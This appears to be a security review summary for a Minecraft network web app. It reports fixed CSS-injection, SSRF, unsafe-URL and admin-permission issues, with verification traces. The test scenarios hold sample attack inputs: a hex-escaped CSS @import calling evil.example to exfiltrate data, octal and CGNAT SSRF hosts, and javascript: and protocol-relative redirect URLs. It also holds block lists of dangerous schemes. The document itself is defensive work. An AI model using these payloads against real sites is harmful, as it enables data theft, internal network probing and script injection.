# Security Summary

**Reviewed Files**: 22
**Issues Resolved**: 4

### Issues Resolved
| Area | File | Line | What Was Happening | Impact | Status | How It Was Fixed |
|---|---|---|---|---|---|---|
| Custom CSS Injection & Exfiltration | `src/utils/networkLogic.ts` | 23 | Admin-supplied custom CSS allowed backslash CSS escapes, `url(...)`, `@font-face`, `@charset`, `@namespace`, `-o-link`, and `<style>` breakout sequences. | High | Fixed | Hardened `validateAndSanitizeCustomCss` (used on both the client and `POST /api/validate-css`) to reject backslash escapes, `@import`, `@font-face`, `@charset`, `@namespace`, `url(`, `<style>`, `expression()`, `javascript:`, `vbscript:`, `behavior:`, `-moz-binding:`, and `-o-link`. |
| Server-Side Request Forgery (SSRF) & Redirects | `src/utils/networkLogic.ts` | 118 | `validateServerHost` used a 3-digit octet pattern that missed 4-character octal IPv4 addresses (`0177.0.0.1`), dotted hex literals, and carrier-grade NAT (`100.64.0.0/10`), while outbound fetches in `server.ts` followed redirects by default. | High | Fixed | Updated `validateServerHost` to inspect any-digit IPv4 octets, reject leading-zero octal/hex/numeric encodings, block CGNAT/private/loopback/reserved ranges and `.localhost`/`.arpa` domains, require an alphabetic TLD, and set `redirect: 'error'` on all outbound fetches in `server.ts`. |
| Unsafe URL Rendering (XSS / Open Redirect) | `src/utils/networkLogic.ts` | 68 | Dynamic Discord invite links, social URLs, avatars, banners, favicons, and internal paths were rendered without scheme or protocol-relative normalization. | High | Fixed | Added `sanitizeSafeUrl` and `sanitizeNavPath` across `App.tsx`, `Navbar.tsx`, `Footer.tsx`, `MinecraftVisuals.tsx`, `HomePage.tsx`, `CommunityPage.tsx`, and `NetworkContext.tsx` to strip control characters, protocol-relative `//` URLs, and non-HTTP(S) schemes (`javascript:`, `vbscript:`, `data:`). |
| Admin RBAC Query & Privilege Escalation | `src/pages/AdminPage.tsx` | 83 | Non-Super Admin staff could see restricted admin tabs or trigger unauthorized Firestore collection queries (`fetchAllUsersPrivate`, `fetchSupportTickets(true)`), and `ServerConfigTab` checked the validation object truthiness instead of `.valid`. | Medium | Fixed | Gated admin sidebar tabs, `SupportAndSettingsTab` sections, `fetchAllUsersPrivate`, and `fetchSupportTickets(true)` by `hasPermission(...)` and `isSuperAdmin`, and fixed `validateServerHost(...).valid` checks with server-side rules enforcement in `firestore.rules`. |

### Safeguards Verified
| Area | File | How It's Protected |
|---|---|---|
| Database Access Control | `firestore.rules` | Enforces verified email and role checks on all reads and writes, bootstraps `aquinanil79@gmail.com` (`email_verified == true`) as Super Admin, isolates `/usersPrivate`, and guards event participant capacity atomically. |
| API Rate Limiting & Headers | `server.ts` | Disables `x-powered-by`, enforces a 64KB JSON body cap, sets iframe-compatible security headers (`X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Permissions-Policy`), and bounds in-memory rate-limit buckets (`MAX_RATE_BUCKETS = 5000`). |
| Error Handling & Leakage | `server.ts` | Returns generic status messages on upstream Mojang, `mcstatus.io`, and Discord widget errors without leaking stack traces or internal fetch URLs. |

## PoC Verification

### 1. CSS Escape & External Resource Injection Bypass

#### Summary
| Field | Value |
|---|---|
| Issue Type | CSS Injection / Data Exfiltration |
| Impact | High |
| Affected File | `src/utils/networkLogic.ts:23` |
| Test Scenario | `POST /api/validate-css` with body `{"css": "\\69mport url(https://evil.example/leak.css);"}` |

#### How It Was Fixed
`validateAndSanitizeCustomCss` rejects any CSS containing backslashes (`\\`), `url(`, `@import`, `@font-face`, `@charset`, `@namespace`, `-o-link`, `<style>`, `expression()`, `javascript:`, `vbscript:`, `behavior:`, or `-moz-binding:`, clearing `sanitized` when any rule matches.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Payload arrives at `POST /api/validate-css` in `server.ts:239` | Passed to `validateAndSanitizeCustomCss` |
| 2 | Reaches `/\\/` and `/url\s*\(/i` checks in `src/utils/networkLogic.ts:33` and `43` | Errors appended, `sanitized` reset to `""` |
| 3 | Response returned and `NetworkContext.tsx:223` refuses to inject invalid CSS into `<style id="stack-cloud-custom-css">` | **Handled Safely** (`valid: false`) |

#### Conclusion
**Fix Verified** - Hex-escaped `@import` and `url()` exfiltration payloads are rejected before storage and never injected into the DOM.

### 2. SSRF via Octal IPv4 & Redirect Following

#### Summary
| Field | Value |
|---|---|
| Issue Type | Server-Side Request Forgery (SSRF) |
| Impact | High |
| Affected File | `src/utils/networkLogic.ts:118` & `server.ts:81` |
| Test Scenario | `GET /api/server-status?edition=java&host=0177.0.0.1` and `host=100.64.0.1` |

#### How It Was Fixed
`validateServerHost` matches any-digit dotted quads (`^(\d+)\.(\d+)\.(\d+)\.(\d+)$`), explicitly rejects leading zeros on octets, blocks loopback/private/CGNAT/reserved ranges, rejects dotted hex/numeric hostnames, requires an alphabetic TLD, and all `fetch()` calls in `server.ts` set `redirect: 'error'`.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Request enters `GET /api/server-status` in `server.ts:76` | Calls `validateServerHost(host)` at `server.ts:81` |
| 2 | `0177.0.0.1` triggers `rawOctets.some((o) => o.length > 1 && o.startsWith('0'))` at `src/utils/networkLogic.ts:147`; `100.64.0.1` triggers CGNAT guard at line `159` | Returns `{ valid: false }` |
| 3 | Route aborts before `fetch()` and returns HTTP `400` | **Handled Safely** |

#### Conclusion
**Fix Verified** - Octal, hex, loopback, CGNAT, and redirect-based SSRF attempts are blocked before any outbound request is made.

### 3. Scriptable & Protocol-Relative URL Rendering

#### Summary
| Field | Value |
|---|---|
| Issue Type | Cross-Site Scripting (XSS) via Unsafe Link/Image Attributes |
| Impact | High |
| Affected File | `src/utils/networkLogic.ts:68` |
| Test Scenario | Discord invite or social link set to `javascript:alert(1)` or `//evil.example/redirect` |

#### How It Was Fixed
`sanitizeSafeUrl` strips control characters, rejects protocol-relative `//` targets, and restricts URLs to `/` local paths or `https:`/`http:` protocols; `sanitizeNavPath` forces in-app paths to begin with a single `/`.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Admin-configured Discord/social/avatar/favicon URL enters render helpers (`Navbar.tsx`, `Footer.tsx`, `HomePage.tsx`, `CommunityPage.tsx`, `NetworkContext.tsx`) | Passed through `sanitizeSafeUrl` or `sanitizeNavPath` |
| 2 | `new URL(...)` in `src/utils/networkLogic.ts:86` sees `javascript:` or `trimmed.startsWith('//')` fails relative check at line `81` | Returns empty string `""` (or `"/"` for navigation) |
| 3 | Unsafe link is omitted from the DOM or neutralized | **Handled Safely** |

#### Conclusion
**Fix Verified** - Malicious `javascript:`, `data:`, and protocol-relative URLs cannot execute scripts or trigger cross-origin redirects.

### 4. Admin UI Privilege & Query Exposure

#### Summary
| Field | Value |
|---|---|
| Issue Type | Missing Role-Based Access Gating |
| Impact | Medium |
| Affected File | `src/pages/AdminPage.tsx:83` & `src/context/NetworkContext.tsx:283` |
| Test Scenario | Signed-in staff member without `manage_players` or `manage_support` permissions opens `/admin` |

#### How It Was Fixed
`AdminPage.tsx`, `NetworkContext.tsx`, `PlayersAndLeaderboardsTab.tsx`, `CommunityAdminTab.tsx`, and `SupportAndSettingsTab.tsx` gate navigation items, role assignment options, `fetchAllUsersPrivate()`, and `fetchSupportTickets(true)` behind `hasPermission(...)` and `isSuperAdmin`, backed by `firestore.rules`.

#### Step-by-Step Trace
| Step | What Happens in the Code | Outcome |
|---|---|---|
| 1 | Authenticated non-Super Admin user loads `NetworkContext` (`src/context/NetworkContext.tsx:350`) and `/admin` (`src/pages/AdminPage.tsx:83`) | `hasPermission(...)` evaluated against `adminRoles` |
| 2 | `loadAdminData(canManagePlayers)` skips `fetchAllUsersPrivate()` unless `manage_players` is granted (`NetworkContext.tsx:287`); `AdminPage` hides unauthorized tabs (`AdminPage.tsx:85`) | Restricted queries and controls omitted |
| 3 | Any forged client write is rejected server-side by `firestore.rules` | **Handled Safely** |

#### Conclusion
**Fix Verified** - Staff users only query and interact with collections permitted by their assigned role, while Firestore rules enforce authorization server-side.
